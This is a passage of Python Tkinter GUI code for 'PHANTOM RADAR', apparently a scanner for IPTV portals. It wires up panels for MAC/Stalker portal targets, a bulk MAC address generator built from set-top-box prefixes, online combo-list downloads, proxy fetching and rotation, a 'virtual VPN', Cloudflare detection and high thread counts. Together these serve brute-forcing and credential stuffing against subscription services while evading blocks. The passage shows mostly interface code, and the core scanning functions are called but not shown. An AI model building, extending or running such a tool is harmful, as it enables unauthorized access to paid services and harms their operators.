        arrow = _tk.Label(hdr, text="▼" if expanded else "▶",
                          fg=accent, bg=PANEL_HI, font=MB, width=2)
        arrow.pack(side='left', padx=(5, 0))
        title_lbl = _tk.Label(hdr, text=f" {title} ", fg=accent,
                              bg=PANEL_HI, font=MS, anchor='w')
        title_lbl.pack(side='left')
        _tk.Frame(inner, bg=accent, height=1).pack(fill='x')
        body_wrap = _tk.Frame(inner, bg=PANEL)
        if expanded:
            body_wrap.pack(fill='both', expand=True, padx=4, pady=3)

        def toggle(_e=None):
            state['open'] = not state['open']
            arrow.config(text="▼" if state['open'] else "▶")
            if state['open']:
                body_wrap.pack(fill='both', expand=True, padx=4, pady=3)
            else:
                body_wrap.pack_forget()
        for w in (hdr, arrow, title_lbl):
            try:
                w.bind('<Button-1>', toggle)
                w.configure(cursor='hand2')
            except Exception:
                pass
        return outer, body_wrap, toggle, state

    def nf_pill(parent, label, cmd, fg=CYAN, bg=PANEL, w=10):
        fam = _get_font_style()
        t = STATE.get('theme', 'Nightfall')
        relief = THEMES.get(t, {}).get('BTN_RELIEF', 'flat')
        bd = THEMES.get(t, {}).get('BTN_BORDER', 0)
        return _tk.Button(parent, text=label, command=cmd, fg=fg, bg=bg,
                          activeforeground=BG, activebackground=fg,
                          relief=relief, bd=bd, font=(fam, 9, "bold"), width=w, cursor='hand2',
                          highlightthickness=1, highlightbackground=BDR,
                          highlightcolor=fg)

    def nf_entry(parent, var, w=20, fg=CYAN, font=None):
        fam = _get_font_style()
        f = font or (fam, 8)
        e = _tk.Entry(parent, textvariable=var, bg=BG2, fg=fg,
                      insertbackground=fg, font=f, relief='flat', bd=0,
                      highlightthickness=1, highlightbackground=BDR,
                      highlightcolor=BDR_HI, width=w)
        _add_clipboard_support(e)
        return e

    def nf_combo(parent, var, values, w=18):
        fam = _get_font_style()
        cb = _ttk.Combobox(parent, textvariable=var, values=list(values),
                           state='readonly', width=w, font=(fam, 8), style='Nightfall.TCombobox')
        return cb

    # ═══════════════════════════════════════════════════════════════
    # HEADER
    # ═══════════════════════════════════════════════════════════════
    hdr = _tk.Frame(root, bg=BG, height=85)
    hdr.pack(fill='x', side='top')
    hdr.pack_propagate(False)
    _tk.Frame(hdr, bg=CYAN, height=2).pack(fill='x', side='bottom')

    logo = _tk.Frame(hdr, bg=BG)
    logo.pack(side='left', padx=12, pady=6)
    _hdr_icon = _load_phantom_photo(54)
    if _hdr_icon is not None:
        _logo_lbl = _tk.Label(logo, image=_hdr_icon, bg=BG, bd=0, highlightthickness=0)
        _logo_lbl.image = _hdr_icon
        _logo_lbl.pack(side='left', padx=(0, 10))
    else:
        _tk.Label(logo, text="📡", fg=CYAN, bg=BG,
                  font=("Segoe UI Emoji", 32)).pack(side='left', padx=(0, 8))
    tl = _tk.Frame(logo, bg=BG)
    tl.pack(side='left')
    _tk.Label(tl, text="PHANTOM RADAR", fg=CYAN, bg=BG,
              font=HDR_F, anchor='w').pack(anchor='w')
    _tk.Label(tl, text="👑 ❖ 𝐌𝐎𝐈𝐒𝐄𝐒 𝐈𝐒𝐀𝐈𝐀𝐇 ❖ 👑", fg=MAG, bg=BG,
              font=("Consolas", 10, "bold"), anchor='w').pack(anchor='w')
    _tk.Label(tl, text="HUNT IN SILENCE · STRIKE IN DARKNESS · VANISH IN SHADOW",
              fg=GOLD, bg=BG, font=("Consolas", 8), anchor='w').pack(anchor='w')

    # Center banner ticker
    center_hdr = _tk.Frame(hdr, bg=BG)
    center_hdr.pack(side='left', fill='x', expand=True)
    banner_var = _tk.StringVar(value="")
    _tk.Label(center_hdr, textvariable=banner_var, fg=GOLD, bg=BG,
              font=("Consolas", 10, "bold")).pack(expand=True)

    # Right: badges + clock
    right = _tk.Frame(hdr, bg=BG)
    right.pack(side='right', padx=12)
    clock_var = _tk.StringVar(value="--:--:--")
    _tk.Label(right, textvariable=clock_var, fg=CYAN, bg=BG,
              font=("Consolas", 20, "bold")).pack(side='right', padx=8)
    status_hdr = _tk.StringVar(value="◌ STANDBY")
    status_lbl = _tk.Label(right, textvariable=status_hdr, fg=BG, bg=YEL,
                           font=MB, padx=10, pady=3)
    status_lbl.pack(side='right', padx=4)
    cf_hdr = _tk.StringVar(value="☁ CF:OFF")
    cf_lbl = _tk.Label(right, textvariable=cf_hdr, fg=TEXT, bg=PANEL,
                       font=MB, padx=6, pady=3, bd=1, relief='solid')
    cf_lbl.pack(side='right', padx=3)
    vpn_hdr = _tk.StringVar(value="🛡 VPN:OFF")
    _tk.Label(right, textvariable=vpn_hdr, fg=TEXT, bg=PANEL,
              font=MB, padx=6, pady=3, bd=1, relief='solid').pack(side='right', padx=3)

    # ═══════════════════════════════════════════════════════════════
    # BODY (3 columns)
    # ═══════════════════════════════════════════════════════════════
    body = _tk.Frame(root, bg=BG)
    body.pack(fill='both', expand=True, padx=6, pady=4)

    # ─── LEFT COLUMN (scrollable) ───
    left = _tk.Frame(body, bg=BG, width=500)
    left.pack(side='left', fill='y')
    left.pack_propagate(False)
    left_canvas = _tk.Canvas(left, bg=BG, highlightthickness=0, width=480)
    left_sb = _tk.Scrollbar(left, orient='vertical', command=left_canvas.yview)
    left_canvas.configure(yscrollcommand=left_sb.set)
    left_sb.pack(side='right', fill='y')
    left_canvas.pack(side='left', fill='both', expand=True)
    left_inner = _tk.Frame(left_canvas, bg=BG)
    left_canvas.create_window(
        (0, 0), window=left_inner, anchor='nw', width=480)
    left_inner.bind('<Configure>',
                    lambda e: left_canvas.configure(scrollregion=left_canvas.bbox('all')))

    def _left_wheel(e):
        try:
            left_canvas.yview_scroll(int(-e.delta / 120), 'units')
        except Exception:
            pass
    left_canvas.bind(
        '<Enter>',
        lambda e: left_canvas.bind_all(
            '<MouseWheel>',
            _left_wheel))
    left_canvas.bind(
        '<Leave>',
        lambda e: left_canvas.unbind_all('<MouseWheel>'))

    # ═══ SCANNER IDENTITY + LANGUAGE (V4 restored) ═══
    id_o, id_f = nf_panel(left_inner, "🪪 SCANNER IDENTITY · LANGUAGE", GRN)
    id_o.pack(fill='x', pady=3)
    id_r1 = _tk.Frame(id_f, bg=PANEL)
    id_r1.pack(fill='x', pady=2)
    _tk.Label(
        id_r1,
        text="Name:",
        fg=DIM,
        bg=PANEL,
        font=MB,
        width=6).pack(
        side='left')
    scanner_name_var = _tk.StringVar(value=SCANNER_USER)
    nf_entry(
        id_r1,
        scanner_name_var,
        w=22,
        font=("Consolas", 11, "bold")).pack(
        side='left',
        fill='x',
        expand=True,
        padx=2)

    def _save_scanner():
        global SCANNER_USER
        SCANNER_USER = (scanner_name_var.get() or '').strip()[
            :40] or DEFAULT_SCANNER_NAME
        _nf_log(f"Scanner → {SCANNER_USER}")
    nf_pill(id_r1, "💾", _save_scanner, fg=GRN, w=3).pack(side='right', padx=1)
    id_r2 = _tk.Frame(id_f, bg=PANEL)
    id_r2.pack(fill='x', pady=2)
    _tk.Label(
        id_r2,
        text="Lang:",
        fg=DIM,
        bg=PANEL,
        font=MB,
        width=6).pack(
        side='left')
    lang_var = _tk.StringVar(value=get_language())
    nf_combo(
        id_r2,
        lang_var,
        LANGUAGES,
        w=14).pack(
        side='left',
        fill='x',
        expand=True,
        padx=2)

    def _apply_lang(*a):
        try:
            set_language(LANGUAGES.index(lang_var.get()))
            apply_language()
            _nf_log(f"Language → {lang_var.get()}")
        except Exception:
            pass
    lang_var.trace_add('write', _apply_lang)

    # ═══ TARGETS PANEL (always visible) ═══
    tgt_o, tgt = nf_panel(
        left_inner, "🎯 TARGETS · DNS · CLOUDFLARE CHECK", CYAN)
    tgt_o.pack(fill='x', pady=3)
    portal_a_var = _tk.StringVar(value=STATE.get('portal', ''))
    portal_b_var = _tk.StringVar(value=STATE.get('portal_secondary', ''))
    mac_var = _tk.StringVar(value=STATE.get('mac_portal', ''))
    dns_status = {'a': _tk.StringVar(value='—'),
                  'b': _tk.StringVar(value='—'),
                  'mac': _tk.StringVar(value='—')}
    cf_status = {'a': _tk.StringVar(value=''),
                 'b': _tk.StringVar(value=''),
                 'mac': _tk.StringVar(value='')}

    def _do_dns_check(key, var, label):
        h = var.get().strip()
        if not h:
            return
        dns_status[key].set("checking...")
        cf_status[key].set("")

        def _w():
            try:
                host = h.replace(
                    'http://',
                    '').replace(
                    'https://',
                    '').split('/')[0].split(':')[0]
                info = dns_info(host)
                status = info.get('status', 'UNKNOWN')
                cf = info.get('cloudflare', False)
                ip = info.get('ip', '-')
                country = info.get('country', '-')
                cc = info.get('country_code', '')
                with STATE_LOCK:
                    STATE['server_ip'] = ip
                    STATE['server_country'] = country
                    STATE['server_cc'] = cc
                    STATE['cloudflare'] = bool(cf)
                if status == 'ONLINE':
                    st_txt = f"✓ ONLINE · {ip} · {country}"
                else:
                    st_txt = f"✗ {status}"
                cf_txt = "☁ CF:YES" if cf else "☁ CF:NO"
                root.after(0, lambda: dns_status[key].set(st_txt))
                root.after(0, lambda: cf_status[key].set(cf_txt))
                _nf_log(
                    f"DNS {label}: {host} → {status} · CF:{ 'YES' if cf else 'NO'} · {country} {cc}")
            except Exception as e:
                root.after(0, lambda: dns_status[key].set(f"✗ ERR"))
                _nf_log(f"DNS err {label}: {e}")
        _threading.Thread(target=_w, daemon=True).start()

    def _add_target_row(parent, label, var, key, fg):
        row = _tk.Frame(parent, bg=PANEL)
        row.pack(fill='x', pady=(2, 0))
        _tk.Label(
            row,
            text=label,
            fg=DIM,
            bg=PANEL,
            font=MB,
            width=6,
            anchor='w').pack(
            side='left')
        nf_entry(
            row,
            var,
            w=28,
            fg=fg).pack(
            side='left',
            fill='x',
            expand=True,
            padx=2)
        nf_pill(row, "⚡ DNS", lambda: _do_dns_check(key, var, label),
                fg=fg, w=8).pack(side='left', padx=1)

        def _hunt_btn(key=key, var=var, lbl=label):
            h = var.get().strip()
            if not h:
                return
            _nf_log(f"HUNT {lbl}: {h}")

            def _w():
                try:
                    host = h.replace(
                        'http://',
                        '').replace(
                        'https://',
                        '').split('/')[0].split(':')[0]
                    info = dns_info(host)
                    ip = info.get('ip', '-')
                    if ip and ip != '-':
                        hosts = find_related_hosts(host, ip)
                        _nf_log(f"HUNT {host} → {len(hosts)} side hosts")
                        for sh in hosts[:10]:
                            _nf_log(
                                f"  { 'ON' if sh.get('online') else 'OFF'} { sh.get( 'host', '-')} { sh.get( 'ip', '-')}")
                except Exception as e:
                    _nf_log(f"Hunt err: {e}")
            _threading.Thread(target=_w, daemon=True).start()
        nf_pill(row, "🎯 HUNT", _hunt_btn, fg=fg, w=8).pack(side='left', padx=1)
        sr = _tk.Frame(parent, bg=PANEL)
        sr.pack(fill='x', pady=(0, 3))
        _tk.Label(sr, text="", bg=PANEL, width=6).pack(side='left')
        _tk.Label(sr, textvariable=dns_status[key], fg=GRN, bg=PANEL,
                  font=MS, anchor='w').pack(side='left', fill='x', expand=True)
        _tk.Label(sr, textvariable=cf_status[key], fg=ORG, bg=PANEL,
                  font=MB, anchor='e').pack(side='right')

    _add_target_row(tgt, "M3U-A", portal_a_var, 'a', CYAN)
    _add_target_row(tgt, "M3U-B", portal_b_var, 'b', GRN)
    _add_target_row(tgt, "MAC", mac_var, 'mac', MAG)

    # ═══ PROXY MANAGER (always visible) ═══
    px_o, px = nf_panel(
        left_inner, "🌐 PROXY MANAGER · FETCH · VALIDATE · PRUNE", GOLD)
    px_o.pack(fill='x', pady=3)
    proxy_count_var = _tk.StringVar(value=f"{len(_PROXY_LIST)} loaded")

    def _refresh_proxy_count():
        try:
            proxy_count_var.set(f"{len(_PROXY_LIST)} loaded")
        except Exception:
            pass
    pr0 = _tk.Frame(px, bg=PANEL)
    pr0.pack(fill='x', pady=2)
    _tk.Label(
        pr0,
        text="Proxies:",
        fg=DIM,
        bg=PANEL,
        font=MB).pack(
        side='left')
    _tk.Label(
        pr0,
        textvariable=proxy_count_var,
        fg=GOLD,
        bg=PANEL,
        font=MB).pack(
        side='left',
        padx=4)

    def _px_fetch():
        _nf_log("Fetching & validating proxies from GitHub...")

        def _w():
            try:
                _do_auto_fetch_proxies_gui(
                    status_cb=lambda m: (
                        _nf_log(m), root.after(
                            0, _refresh_proxy_count)))
            except Exception as e:
                _nf_log(f"Proxy fetch err: {e}")
        _threading.Thread(target=_w, daemon=True).start()
    _fetch_btn = nf_pill(
        pr0,
        "⬇ FETCH PROXIES",
        _px_fetch,
        fg=GOLD,
        w=15)
    _fetch_btn.configure(font=(_get_font_style(), 8, "bold"))
    _fetch_btn.pack(side='right')
    pr1 = _tk.Frame(px, bg=PANEL)
    pr1.pack(fill='x', pady=2)

    def _px_load():
        p = _filedialog.askopenfilename(
            title="Proxy file", filetypes=[
                ("Text", "*.txt")])
        if not p:
            return
        try:
            with open(p, 'r', encoding='utf-8', errors='ignore') as f:
                lines = [L.strip()
                         for L in f if L.strip() and not L.startswith('#')]
            with _PROXY_LOCK:
                _PROXY_LIST.clear()
                for L in lines:
                    np_ = _normalize_proxy_line(L)
                    if np_:
                        _PROXY_LIST.append(np_)
            _refresh_proxy_count()
            _nf_log(f"Loaded {len(_PROXY_LIST)} proxies from file")
        except Exception as e:
            _nf_log(f"Load err: {e}")
    nf_pill(
        pr1,
        "📂 LOAD FILE",
        _px_load,
        fg=GRN,
        w=12).pack(
        side='left',
        padx=1)

    def _px_prune():
        with _PROXY_LOCK:
            _current = list(_PROXY_LIST)
        if not _current:
            _nf_log("Prune: proxy pool is empty")
            return
        _nf_log(f"Prune: validating {len(_current)} proxies (60s budget)...")
        try: _EARLY_STOP.clear()
        except Exception: pass
        
        def _w():
            try:
                _working = _validate_proxies(_current, time_budget=60.0)
                with _PROXY_LOCK:
                    _PROXY_LIST[:] = list(_working)
                    _remaining = len(_working)
                try:
                    _save_validated_proxies(_working)
                except Exception:
                    pass
                try:
                    root.after(0, _refresh_proxy_count)
                except Exception:
                    pass
                _nf_log(f"Prune: {len(_current)} → {_remaining} alive")
            except Exception as e:
                _nf_log(f"Prune err: {e}")
        _threading.Thread(target=_w, daemon=True, name="proxy-prune").start()
    nf_pill(
        pr1,
        "🧹 PRUNE DEAD",
        _px_prune,
        fg=RED,
        w=12).pack(
        side='left',
        padx=1)
    pr2 = _tk.Frame(px, bg=PANEL)
    pr2.pack(fill='x', pady=2)
    _tk.Label(pr2, text="Type:", fg=DIM, bg=PANEL, font=MS).pack(side='left')
    ptype_var = _tk.StringVar(value=STATE.get('proxy_type', 'mixed'))
    for val, lbl in (('mixed', 'MIX'), ('http', 'HTTP'),
                     ('socks4', 'S4'), ('socks5', 'S5')):
        _tk.Radiobutton(pr2, text=lbl, variable=ptype_var, value=val,
                        fg=CYAN, bg=PANEL, selectcolor=BG2, font=MS,
                        indicatoron=False, width=5, relief='flat', bd=1,
                        command=lambda: STATE.update(
                            {'proxy_type': ptype_var.get()})
                        ).pack(side='left', padx=1)

    # ═══ MAC GENERATOR (always visible) ═══
    mg_o, mg = nf_panel(
        left_inner, "🪖 MAC GENERATOR · MODE · TARGET · OUIs", MAG)
    mg_o.pack(fill='x', pady=3)
    mac_gen_var = _tk.BooleanVar(value=STATE.get('mac_autogen', True))
    _tk.Checkbutton(mg, text="☑ ENABLE AUTO-GENERATION", variable=mac_gen_var,
                    fg=MAG, bg=PANEL, selectcolor=BG2, font=MB, anchor='w',
                    command=lambda: STATE.update(
                        {'mac_autogen': mac_gen_var.get()})
                    ).pack(fill='x', padx=4, pady=2)
    mr1 = _tk.Frame(mg, bg=PANEL)
    mr1.pack(fill='x', pady=2)
    _tk.Label(
        mr1,
        text="Mode:",
        fg=DIM,
        bg=PANEL,
        font=MS,
        width=8).pack(
        side='left')
    mac_gen_mode_var = _tk.StringVar(value=STATE.get('mac_gen_mode', 'random'))
    nf_combo(
        mr1, mac_gen_mode_var, [
            "random", "cascade"], w=15).pack(
        side='left', padx=2)
    mac_gen_mode_var.trace_add('write',
                               lambda *a: STATE.update({'mac_gen_mode': mac_gen_mode_var.get()}))
    mr2 = _tk.Frame(mg, bg=PANEL)
    mr2.pack(fill='x', pady=2)
    _tk.Label(
        mr2,
        text="Prefix:",
        fg=DIM,
        bg=PANEL,
        font=MS,
        width=8).pack(
        side='left')
    prefix_opts = [oui for oui, _ in MAC_TYPE_CATALOG]
    mac_prefix_var = _tk.StringVar(
        value=prefix_opts[0] if prefix_opts else "00:1A:79")
    nf_combo(mr2, mac_prefix_var, prefix_opts, w=15).pack(side='left', padx=2)
    mr3 = _tk.Frame(mg, bg=PANEL)
    mr3.pack(fill='x', pady=2)
    _tk.Label(
        mr3,
        text="Target:",
        fg=DIM,
        bg=PANEL,
        font=MS,
        width=8).pack(
        side='left')
    mac_target_var = _tk.StringVar(value="UNLIMITED")
    nf_combo(mr3, mac_target_var,
             ["UNLIMITED", "500", "5K", "50K", "500K", "1M", "2M"], w=15
             ).pack(side='left', padx=2)

    def _apply_mac_target(*a):
        try:
            v = mac_target_var.get()
            n = 0 if v == "UNLIMITED" else int(
                v.replace(
                    'K', '000').replace(
                    'M', '000000'))
            with STATE_LOCK:
                STATE['mac_gen_target'] = n
            _nf_log(f"MAC target → {v}")
        except Exception:
            pass
    mac_target_var.trace_add('write', _apply_mac_target)

    # ═══ MAC PATH PULLDOWN (V4 restored) ═══
    mpath_o, mpath_f = nf_panel(left_inner, "🪖 MAC PATH / STALKER", BLU)
    mpath_o.pack(fill='x', pady=3)
    path_opts = ["AUTO-TRY ALL PATHS (recommended)"]
    path_map = {}
    for _pi, (_pp, _pl, _pv) in enumerate(MAC_PATH_CATALOG):
        _pd = f"{_pi + 1}) {_pp} — {_pl}" + \
            (f" [{_pv}]" if _pv != 'default' else "")
        path_opts.append(_pd)
        path_map[_pd] = (_pp, _pv)
    mac_path_choice = _tk.StringVar(value=path_opts[0])
    nf_combo(
        mpath_f,
        mac_path_choice,
        path_opts,
        w=35).pack(
        fill='x',
        padx=4,
        pady=2)

    def _sync_path(*a):
        try:
            sel = mac_path_choice.get()
            if sel.startswith("AUTO-TRY"):
                STATE['mac_auto_path'] = True
                _nf_log("MAC: auto-try all paths")
            elif sel in path_map:
                _pp, _pv = path_map[sel]
                STATE['mac_auto_path'] = False
                STATE['mac_path'] = _pp
                _nf_log(f"MAC path: {_pp} [{_pv}]")
        except Exception:
            pass
    mac_path_choice.trace_add('write', _sync_path)

    # ═══ MAC TYPES — COLLAPSIBLE DROPDOWN (user asked for this) ═══
    mt_outer, mt_body, mt_toggle, mt_state = nf_collapsible(
        left_inner, f"📋 MAC TYPES — { len(MAC_TYPE_CATALOG)} OUIs (click to toggle)", ORG,
        expanded=False)
    mt_outer.pack(fill='x', pady=3)
    mt_btn_row = _tk.Frame(mt_body, bg=PANEL)
    mt_btn_row.pack(fill='x', pady=2)
    mac_oui_vars = {}
    for oui, _lbl in MAC_TYPE_CATALOG:
        mac_oui_vars[oui] = _tk.BooleanVar(value=(oui in MAC_OUI_SELECTED))

    def _select_all_oui():
        with MAC_OUI_LOCK:
            MAC_OUI_SELECTED.clear()
            for oui, _ in MAC_TYPE_CATALOG:
                MAC_OUI_SELECTED.add(oui)
        for v in mac_oui_vars.values():
            v.set(True)
        _nf_log(f"All {len(MAC_TYPE_CATALOG)} MAC OUIs selected")

    def _select_none_oui():
        with MAC_OUI_LOCK:
            MAC_OUI_SELECTED.clear()
        for v in mac_oui_vars.values():
            v.set(False)
        _nf_log("No MAC OUIs selected")

    def _select_default_oui():
        with MAC_OUI_LOCK:
            MAC_OUI_SELECTED.clear()
            MAC_OUI_SELECTED.update({'00:1A:79', '00:1B:79'})
        for oui, v in mac_oui_vars.items():
            v.set(oui in MAC_OUI_SELECTED)
        _nf_log("MAC OUIs → default (2)")
    nf_pill(
        mt_btn_row,
        "ALL",
        _select_all_oui,
        fg=GRN,
        w=4).pack(
        side='left',
        padx=1)
    nf_pill(
        mt_btn_row,
        "NONE",
        _select_none_oui,
        fg=RED,
        w=5).pack(
        side='left',
        padx=1)
    nf_pill(
        mt_btn_row,
        "2 DEF",
        _select_default_oui,
        fg=YEL,
        w=6).pack(
        side='left',
        padx=1)
    mt_count_var = _tk.StringVar(value=f"{len(MAC_OUI_SELECTED)} selected")
    _tk.Label(
        mt_btn_row,
        textvariable=mt_count_var,
        fg=DIM,
        bg=PANEL,
        font=MS).pack(
        side='right')
    mt_grid_canvas = _tk.Canvas(
        mt_body,
        bg=PANEL,
        height=180,
        highlightthickness=0)
    mt_grid_sb = _tk.Scrollbar(
        mt_body,
        orient='vertical',
        command=mt_grid_canvas.yview)
    mt_grid_canvas.configure(yscrollcommand=mt_grid_sb.set)
    mt_grid_sb.pack(side='right', fill='y')
    mt_grid_canvas.pack(side='left', fill='both', expand=True)
    mt_grid = _tk.Frame(mt_grid_canvas, bg=PANEL)
    mt_grid_canvas.create_window((0, 0), window=mt_grid, anchor='nw')
    mt_grid.bind('<Configure>',
                 lambda e: mt_grid_canvas.configure(scrollregion=mt_grid_canvas.bbox('all')))
    for i, (oui, label) in enumerate(MAC_TYPE_CATALOG):
        v = mac_oui_vars[oui]

        def _tog(o=oui, vv=v):
            with MAC_OUI_LOCK:
                if vv.get():
                    MAC_OUI_SELECTED.add(o)
                else:
                    MAC_OUI_SELECTED.discard(o)
            mt_count_var.set(f"{len(MAC_OUI_SELECTED)} selected")
        cb = _tk.Checkbutton(mt_grid, text=f"{oui} {label[:12]}", variable=v,
                             command=_tog, fg=MAG, bg=PANEL, selectcolor=BG2,
                             font=MS, anchor='w')
        cb.grid(row=i // 2, column=i % 2, sticky='w', padx=2, pady=0)

    # ═══ PROXY SLOTS · DUSK/UMBRA/MIDNIGHT/ECLIPSE/SHADOW ═══
    ps_o, ps_b, _ps_t, _ps_s = nf_collapsible(
        left_inner, "🎖 PROXY SLOTS · 5 NIGHTFALL NODES", ORG, expanded=False)
    ps_o.pack(fill='x', pady=3)
    _ps_colors = {
        'recon': GRN,
        'ghost': BLU,
        'reaper': RED,
        'wraith': MAG,
        'spectre': CYAN}
    for _slot in PROXY_SLOT_KEYS:
        _pr = _tk.Frame(ps_b, bg=PANEL)
        _pr.pack(fill='x', pady=2)
        _pc = _ps_colors.get(_slot, CYAN)
        _tk.Label(_pr, text=PROXY_SLOT_LABELS[_slot], fg=_pc, bg=PANEL,
                  font=MB, width=10, anchor='w').pack(side='left')
        _pv = _tk.StringVar(value='(empty)')
        _tk.Label(_pr, textvariable=_pv, fg=TEXT, bg=PANEL, font=MS,
                  anchor='w').pack(side='left', fill='x', expand=True)
        _pcnt = _tk.StringVar(value='0')
        _tk.Label(_pr, textvariable=_pcnt, fg=CYAN, bg=PANEL, font=MB,
                  width=5).pack(side='right', padx=3)

        def _pk(s=_slot, vv=_pv, cc=_pcnt):
            p = _filedialog.askopenfilename(
                title=f"Load {PROXY_SLOT_LABELS[s]}")
            if p:
                n = load_proxy_slot(s, p)
                vv.set(_C.path.basename(p))
                cc.set(str(n))
                _nf_log(f"Slot {PROXY_SLOT_LABELS[s]}: {n}")

        def _clr(s=_slot, vv=_pv, cc=_pcnt):
            clear_proxy_slot(s)
            vv.set('(empty)')
            cc.set('0')
        nf_pill(_pr, "📂", _pk, fg=_pc, w=2).pack(side='right', padx=1)
        nf_pill(_pr, "✖", _clr, fg=RED, w=2).pack(side='right', padx=1)

    # ═══ VIRTUAL VPN ═══
    vpn_o, vpn_b, _v_t, _v_s = nf_collapsible(
        left_inner, "🛡 VIRTUAL VPN · COUNTRY TUNNEL", GRN, expanded=False)
    vpn_o.pack(fill='x', pady=3)
    vpn_on = _tk.BooleanVar(value=STATE.get('vpn_enabled', False))
    vpn_best = _tk.BooleanVar(value=False)
    _tk.Checkbutton(vpn_b, text="🔌 ENABLE VPN", variable=vpn_on,
                    fg=GRN, bg=PANEL, selectcolor=BG2, font=MB
                    ).pack(anchor='w', padx=6, pady=2)
    _tk.Checkbutton(vpn_b, text="⚡ BEST SERVER (fastest)", variable=vpn_best,
                    fg=GOLD, bg=PANEL, selectcolor=BG2, font=MB
                    ).pack(anchor='w', padx=6, pady=2)
    _tk.Label(vpn_b, text="Country:", fg=DIM, bg=PANEL, font=MS
              ).pack(anchor='w', padx=6, pady=(4, 0))
    _vlbls = [f"{flag} {name} ({cc})" for cc, name, flag in VPN_COUNTRIES]
    _vch = _tk.StringVar(value=_vlbls[0])
    nf_combo(vpn_b, _vch, _vlbls, w=32).pack(fill='x', padx=6, pady=2)
    vpn_status = _tk.StringVar(value='OFF')
    _tk.Label(vpn_b, textvariable=vpn_status, fg=CYAN, bg=PANEL, font=MS
              ).pack(anchor='w', padx=6)

    def _vpn_apply():
        try:
            cc = re.search(r'\((\w{2})\)', _vch.get()).group(1)
        except Exception:
            cc = 'US'
        if vpn_on.get():
            mode = 'auto' if vpn_best.get() else 'manual'
            vpn_enable(
                country_code=cc,
                mode=mode,
                status_cb=lambda m: _nf_log(m))
            STATE['vpn_enabled'] = True
            STATE['vpn_country'] = cc
            vpn_status.set(f'CONNECTING to {cc}...')
        else:
            vpn_disable()
            STATE['vpn_enabled'] = False
            vpn_status.set('OFF')
    nf_pill(
        vpn_b,
        "▶ APPLY VPN",
        _vpn_apply,
        fg=GRN,
        w=14).pack(
        fill='x',
        padx=6,
        pady=4)

    # ═══ MAC COMBO TEAMS · APEX/TITAN/OMEGA ═══
    mc_o, mc_b, _mc_t, _mc_s = nf_collapsible(
        left_inner, "🪖 NIGHTFALL MAC · APEX · TITAN · OMEGA", CYAN, expanded=False)
    mc_o.pack(fill='x', pady=3)
    for _sk, _lbl, _col in (('spartan', 'APEX', CYAN),
                            ('titan', 'TITAN', MAG), ('vanguard', 'OMEGA', ORG)):
        _mr = _tk.Frame(mc_b, bg=PANEL)
        _mr.pack(fill='x', pady=2)
        _tk.Label(
            _mr,
            text=f"{_lbl} NODE",
            fg=_col,
            bg=PANEL,
            font=MB,
            width=12,
            anchor='w').pack(
            side='left')
        _mv = _tk.StringVar(
            value=_C.path.basename(
                STATE.get(
                    'mac_combo_' + _sk,
                    '') or '') or '—')
        _tk.Label(_mr, textvariable=_mv, fg=TEXT, bg=PANEL, font=MS,
                  anchor='w').pack(side='left', fill='x', expand=True)
        _mc2 = _tk.StringVar(value='0')
        _tk.Label(_mr, textvariable=_mc2, fg=_col, bg=PANEL, font=MB,
                  width=5).pack(side='right', padx=3)

        def _pk(s=_sk, vv=_mv, cc=_mc2, lbl=_lbl):
            p = _filedialog.askopenfilename(title=f"Load {lbl}")
            if p:
                STATE['mac_combo_' + s] = p
                vv.set(_C.path.basename(p))
                try:
                    with open(p, 'r', encoding='utf-8', errors='ignore') as fh:
                        n = sum(
                            1 for L in fh if ':' in L and not L.startswith('#'))
                    cc.set(str(n))
                except Exception:
                    cc.set('?')

        def _onl(s=_sk, vv=_mv, cc=_mc2, lbl=_lbl):
            def _w():
                p = download_online_combo(force=True, slot=s)
                if p:
                    STATE['mac_combo_' + s] = p
                    root.after(0, lambda: vv.set(_C.path.basename(p)))
                    try:
                        with open(p, 'r', encoding='utf-8', errors='ignore') as fh:
                            n = sum(
                                1 for L in fh if ':' in L and not L.startswith('#'))
                        root.after(0, lambda: cc.set(str(n)))
                    except Exception:
                        pass
                    _nf_log(f"{lbl} online OK")
                else:
                    _nf_log(f"{lbl} online FAILED")
            _threading.Thread(target=_w, daemon=True).start()
        nf_pill(_mr, "📂", _pk, fg=_col, w=2).pack(side='right', padx=1)
        nf_pill(_mr, "☁", _onl, fg=_col, w=2).pack(side='right', padx=1)

    # ═══ SCAN SETTINGS (collapsible) ═══
    st_outer, st_body, st_toggle, st_state = nf_collapsible(
        left_inner, "⚙ SCAN SETTINGS · ENGINE · THREADS · TOGGLES", GRN, expanded=True)
    st_outer.pack(fill='x', pady=3)
    se1 = _tk.Frame(st_body, bg=PANEL)
    se1.pack(fill='x', pady=2)
    _tk.Label(
        se1,
        text="Engine:",
        fg=DIM,
        bg=PANEL,
        font=MS,
        width=9).pack(
        side='left')
    engine_var = _tk.StringVar(value=STATE.get('scan_engine', 'curl_cffi'))
    nf_combo(se1, engine_var, ["curl_cffi", "auto", "cloudscraper", "requests"], w=16
             ).pack(side='left', padx=2)
    engine_var.trace_add('write',
                         lambda *a: STATE.update({'scan_engine': engine_var.get()}))
    se2 = _tk.Frame(st_body, bg=PANEL)
    se2.pack(fill='x', pady=2)
    _tk.Label(
        se2,
        text="Threads:",
        fg=DIM,
        bg=PANEL,
        font=MS,
        width=9).pack(
        side='left')
    threads_var = _tk.StringVar(value=str(STATE.get('threads', 256)))
    nf_entry(se2, threads_var, w=8).pack(side='left', padx=2)

    def _upd_threads(*a):
        try:
            n = max(1, min(512, int(threads_var.get() or 256)))
            with STATE_LOCK:
                STATE['threads'] = n
        except Exception:
            pass
    threads_var.trace_add('write', _upd_threads)
    _tk.Label(
        se2,
        text="Delay ms:",
        fg=DIM,
        bg=PANEL,
        font=MS,
        width=8).pack(
        side='left',
        padx=(
            8,
             0))
    delay_var = _tk.StringVar(value=str(STATE.get('delay_ms', 0)))
    nf_entry(se2, delay_var, w=6).pack(side='left', padx=2)

    def _upd_delay(*a):
        try:
            with STATE_LOCK:
                STATE['delay_ms'] = max(0, int(delay_var.get() or 0))
        except Exception:
            pass
    delay_var.trace_add('write', _upd_delay)
    se_wf = _tk.Frame(st_body, bg=PANEL)
    se_wf.pack(fill='x', pady=2)
    _tk.Label(se_wf, text="Waterfall:", fg=DIM, bg=PANEL, font=MS, width=9).pack(side='left')
    waterfall_var = _tk.StringVar(value=STATE.get('waterfall_mode', 'none'))
    nf_combo(se_wf, waterfall_var, ["none", "upper", "lower", "both"], w=12
             ).pack(side='left', padx=2)
    waterfall_var.trace_add('write', lambda *a: STATE.update({'waterfall_mode': waterfall_var.get()}))

    se3 = _tk.Frame(st_body, bg=PANEL)
    se3.pack(fill='x', pady=2)
    _tk.Label(
        se3,
        text="Hit Limit:",
